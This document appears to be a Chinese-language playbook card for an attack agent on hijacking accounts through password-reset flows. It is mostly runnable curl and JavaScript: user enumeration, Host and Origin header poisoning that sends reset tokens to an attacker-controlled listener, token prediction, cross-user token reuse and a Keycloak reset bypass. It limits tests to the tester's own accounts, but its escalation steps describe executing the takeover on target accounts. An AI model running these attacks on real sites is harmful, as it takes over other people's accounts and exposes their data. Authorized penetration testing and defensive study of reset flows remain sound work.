---
name: password-reset-ato
aliases: ["找回密码能不能劫持", "重置链接的token能不能猜", "Host头投毒改重置链接", "忘记密码那里打进去"]
description: >-
  找回密码流程的接管工序。触发：站点有「忘记密码/重置密码/找回账号」入口、
  重置链接形如 ?token=xxx、或要判重置 token 会不会被别人用。
  产出：可接管的重置路径（Host/Origin 投毒、token 可预测、token 不绑用户）+ 原始请求。
group: auth
chain_stage: ③ 生命周期·找回面
absorbed:
  - account-recovery-flow-mining
  - reset-token-hijack
  - keycloak-reset-flow
  - reset-token-surface 的 T1–T5 外泄面
version: 1.0.0
---

# 找回密码接管

## 一、触发信号

- 登录页有「忘记密码 / Forgot password」，且流程走邮件或短信。
- 重置链接形如 `https://<TARGET>/reset?token=<HEX>`、`?code=`、`?key=`、`#/reset/<b64>`。
- 找回入口有多条分支（密保问题 / 绑定地址 / 解除谷歌验证 / 账号找回），每条是独立的面；已能读页面但进不去账号时，重置面是「不碰原密码也能接管」的那条路。
- 已经能读页面但进不去账号——重置面是「不碰原密码也能接管」的那条路。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用受害者维度的 token/code（或投毒后截获的链接）改掉了目标账号密码，随后**用新密码登录成功并读到该账号数据** | 目标账号 + 投毒头 + 截获方式 + 登录回显 |
| `unverified` | token 被接受但只落到「密码已更新」，没复登；或投毒后 `<VPS>` 收到请求但没收到 token | 请求 + 响应 + 缺的那一步 |
| `hint` | token 短/可解码/不含用户标识、重置页缺 `Cache-Control`、重置页引第三方资源、响应体回显 token | 证据 + 坐标，不进报告 |
| `false-positive` | 给自己账号重置成功被写成接管；邮件没发出去就判投毒成功；token 只是 base64(email) 但改不了别人 | 排除原因 |

硬门槛：① 只打自己注册的对照账号，要证明「能接管别人」用**自己两个账号**交叉（A 的 token 改 B，成立即证明不绑用户）；② Host/Origin 投毒必须以 `<VPS>`/`<COLLAB>` 侧**收到带 token 的请求**为证，不是以「服务器回 200」为证；③ token 可预测要给出「能推出下一个」的证据（解码出 email/时间戳/自增，或同参数量次后算得出）。

## 三、命令

### 3.1 把找回接口全抓出来（不猜路径）

```javascript
// 浏览器控制台粘这段，然后走一遍「忘记密码」
window.__reqs=[]; const of=window.fetch;
window.fetch=function(...a){try{window.__reqs.push({u:(a[0]&&a[0].url)||String(a[0]),b:a[1]&&a[1].body});}catch(e){} return of.apply(this,a);};
const oo=XMLHttpRequest.prototype.open, os=XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.open=function(m,u){this.__u=u;return oo.apply(this,arguments);};
XMLHttpRequest.prototype.send=function(b){try{window.__reqs.push({u:this.__u,b:b});}catch(e){} return os.apply(this,arguments);};
// React 受控组件要用原生 setter 才进 state：Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set.call(input,'<USER_A>') + dispatchEvent(new Event('input',{bubbles:true}))
// set.call(input,'<USER_A>'); input.dispatchEvent(new Event('input',{bubbles:true}));
```

### 3.2 第一步回显即泄漏（免登录数据面）

```bash
T="https://<TARGET>"
for u in "<USER_A>" "<USER_B>" "zq7x9k2m4p"; do
  printf '%-16s ' "$u"; curl -sk -X POST "$T/api/user/forget" -H 'Content-Type: application/json' -d "{\"username\":\"$u\"}"; echo
done
```

典型：`{"code":40059,"message":"用户没有绑定地址"}` = 存在未绑；`{"code":40000,"message":"用户不存在"}` = 无此号；带 `u_amount/t_amount/address` 的 = **免登录吐资金数据**（记未授权 PII，交 `api-data-exfil`）。

### 3.3 Host / Origin / Referer 投毒（重置链接指向我）

```bash
T="https://<TARGET>"; EP="$T/api/v1/users/forgotPassword"; CT='Content-Type: application/json'
for H in "Host: <COLLAB>" "X-Forwarded-Host: <COLLAB>" "X-Forwarded-Server: <COLLAB>" \
         "Forwarded: host=<COLLAB>" "Origin: https://<COLLAB>" "Referer: https://<COLLAB>/reset"; do
  printf '%-32s ' "$H"
  curl -sk -o /dev/null -w '%{http_code}\n' -X POST "$EP" -H "$CT" -H "$H" -d '{"email":"<USER_A_EMAIL>"}'
done
```

同时在 `<VPS>` 起监听（`python3 -m http.server 80` 或 `nc -lvnp 80`），看有没有 `GET /user/resetPassword?token=...`。拿到立刻用：

```bash
curl -sk -X POST "$T/api/v1/users/resetPassword" -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN>","password":"Nw!Pass2026"}'
```

坑：反代若写了 `proxy_set_header Origin` 会覆盖注入 ⇒ 直接打后端口（常 8080）；有的版本只认 `Referer` 不认 `Origin`，两个都发；token 常只有 10 分钟，拿到就用。

### 3.4 token 可预测（收 10 张自己账号的 token 比对）

```bash
for i in $(seq 1 10); do
  curl -sk -X POST "https://<TARGET>/api/user/forget" -H 'Content-Type: application/json' -d '{"username":"<USER_A>"}' -o /dev/null
  sleep 1      # 从自己邮箱/收件池取最新链接里的 token，追加进 /tmp/tokens.txt
done
python3 - <<'PY'
import base64, hashlib
for t in [l.strip() for l in open('/tmp/tokens.txt') if l.strip()]:
    print("len=%-4d" % len(t), t[:48])
    for f in (bytes.fromhex, lambda s: base64.urlsafe_b64decode(s + '='*(-len(s)%4))):
        try: print("   decoded:", f(t)[:64])
        except Exception: pass
    print("   md5(email)?", hashlib.md5(b"<USER_A_EMAIL>").hexdigest()[:32] == t[:32])
PY
```

判据：长度 < 16、解码含 email/时间戳/自增、或等于某哈希前缀 ⇒ 可预测，`hint` 升 `confirmed` 要真造出下一个 token 并改成功。纯随机 6 位 code 且每出口 2 次即 429 ⇒ 当场判死。

### 3.5 token 不绑用户（A 的票改 B）

```bash
curl -sk -X POST "https://<TARGET>/api/user/reset" -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN_OF_A>","username":"<USER_B>","password":"Nw!Pass2026"}'
curl -sk -X POST "https://<TARGET>/api/user/reset/<USER_B>" -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN_OF_A>","password":"Nw!Pass2026"}'
```

回「密码已更新」且**用 B 的新密码登录成功** ⇒ 不绑用户，`confirmed`；只回 200 但登不进 ⇒ 服务端按 token 内部记录落库，`false-positive`。

### 3.6 复用与过期

```bash
for i in 1 2; do
  curl -sk -o /dev/null -w "use$i %{http_code}\n" -X POST "https://<TARGET>/api/user/reset" \
    -H 'Content-Type: application/json' -d "{\"token\":\"<TOKEN_OF_A>\",\"password\":\"Nw!Pass$i\"}"
done
curl -sk -X POST "https://<TARGET>/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"<USER_A>","password":"Nw!Pass1"}'      # 改完能否复登
```

第二次仍 `200` 且能复登 ⇒ 一次性失效缺失（`hint`，串 `session-token-lifecycle`）。

### 3.7 Referer 与缓存/参数外泄（T1/T2/T5）

```bash
curl -sk -D - -o /dev/null "https://<TARGET>/reset?token=<TOKEN_OF_A>" | grep -iE 'cache-control|age|x-cache'
curl -sk "https://<TARGET>/reset?token=<TOKEN_OF_A>" | grep -oE 'src="https?://[^"]+|href="https?://[^"]+' | sort -u
```

`token` 在 GET 参数 ⇒ 进访问日志、代理日志、浏览器历史（T2）；重置页加载外域图片/脚本 ⇒ token 随 `Referer` 出境（T1）；缺 `Cache-Control` ⇒ CDN 缓存带 token 的页面（T5）。三者任一成立记 `hint`，能拿到别人的 token 才是 `confirmed`。

### 3.8 产品级旁路（命中就不用猜）

```bash
# Keycloak reset-credentials 流程旁路（26.x 系列）
curl -sk "https://<TARGET>/realms/<REALM>/login-actions/reset-credentials?client_id=account-console" \
  | grep -oE '(session_code|tab_id|execution)=[^"&]+'
# 拿到三参数后直接 POST 到 UPDATE_PASSWORD 执行项改密（执行项 id 从 /admin/realms/<REALM>/authentication/flows/reset-credentials/executions 读）
# /admin/realms/<REALM>/authentication/flows/reset-credentials/executions 读
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| Host/Origin 投毒截获 token | 改密 → 登录 → 取数 | `account-takeover-chain` |
| token 不绑用户（A 改 B） | 对目标账号执行一次 | `account-takeover-chain` |
| 可预测 token | 批量推 → 抢在过期前用 | 本卡 §3.4 |
| 找回端点免登录吐余额/手机 | 记未授权 PII，定级取数 | `api-data-exfil` |
| 改密后旧会话仍有效 | 长期停留 | `session-token-lifecycle` |
| 找回要求解除谷歌验证 | 走第二因子面 | `mfa-bypass` |
| 重置需短信码且限流 2 次/出口 | 现场判死，换面 | `auth-oracle-enum` |

## 五、常见假阴性

1. **只看第一种找回方式**：一次实现常给四条（密保 / 绑定地址 / 账号找回 / 解除谷歌验证），最松的往往是第三条。
2. **拿不存在账号的第一句报错当判据**：`登录名长度必须是 6 至 18 位之间` 是格式层，先补长度达标的假名。
3. **邮件没到就判投毒失败**：投毒成立只要求服务端把 `<COLLAB>` 拼进链接，可先用自建 SMTP 捕获或看响应体里的链接片段。
4. **反代覆盖头**：`proxy_set_header Origin` 使注入失效，必须直连后端口再试一次。
5. **token 一次性被当缺陷**：一次一换是正常设计；缺陷是**复用仍有效**或**换用户仍有效**。
6. **等邮件再动手 / 把自己的重置当接管**：token 常 10 分钟就过期，链路先跑通再对目标执行；自己改自己密码不是漏洞，必须 A 的凭据作用于 B。

## 六、清理与留痕

- 重置动作会改目标数据：只用自己注册的对照账号；对他人账号执行前先把「已证明可行」的证据备齐。
- 落地：`runs/reset-<target>/` 存 `flow.txt`（四步原始请求）、`tokens.txt`（token 样本）、`poison.txt`（投毒头 + `<VPS>` 侧收到的原始请求）；`<VPS>` 监听与临时 HTTP 服务用完即停，`/tmp/tokens.txt` 用后 `shred -u`。
- 改过的密码要回写：交付说明列明「哪个账号、原密码、新密码」，避免交接后互相锁死。

## 七、与相邻卡分工

- `auth-oracle-enum`：本卡用找回端点做**写**操作；只拿它当存在性 oracle 在那边。
- `account-takeover-chain`：本卡把重置面打通，四刀的排序在那边。
- `oauth-saml-sso`：重置流程挂在 IdP（Keycloak/authentik）时，流程参数与断言面在那边。
- `mfa-bypass`：「重置流程不要求 2FA」是绕 2FA 的入口，判定在那卡收口；改密后旧会话是否失效见 `session-token-lifecycle`。
- `session-token-lifecycle`：改密后旧会话是否失效，本卡只取证不断言。
